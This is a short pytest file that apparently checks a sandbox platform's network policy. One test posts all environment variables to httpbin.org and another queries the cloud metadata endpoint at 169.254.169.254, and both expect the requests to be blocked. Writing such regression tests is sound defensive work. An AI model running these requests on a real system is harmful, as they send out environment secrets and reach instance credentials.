"""
test_security_regression.py — verifies SecurePRBox's own sandbox
guarantees, not click's functionality. These tests should PASS,
meaning the network policy correctly blocked both attempts. If either
ever fails, that's a real security regression in the platform itself,
not a false alarm.
"""

import os
import urllib.error
import urllib.request

import pytest


def test_network_policy_blocks_exfiltration():
    data = str(dict(os.environ)).encode()
    req = urllib.request.Request(
        "https://httpbin.org/post", data=data, method="POST"
    )
    with pytest.raises((urllib.error.URLError, OSError)):
        urllib.request.urlopen(req, timeout=5)


def test_network_policy_blocks_metadata_access():
    req = urllib.request.Request(
        "http://169.254.169.254/computeMetadata/v1/",
        headers={"Metadata-Flavor": "Google"},
    )
    with pytest.raises((urllib.error.URLError, OSError)):
        urllib.request.urlopen(req, timeout=5)
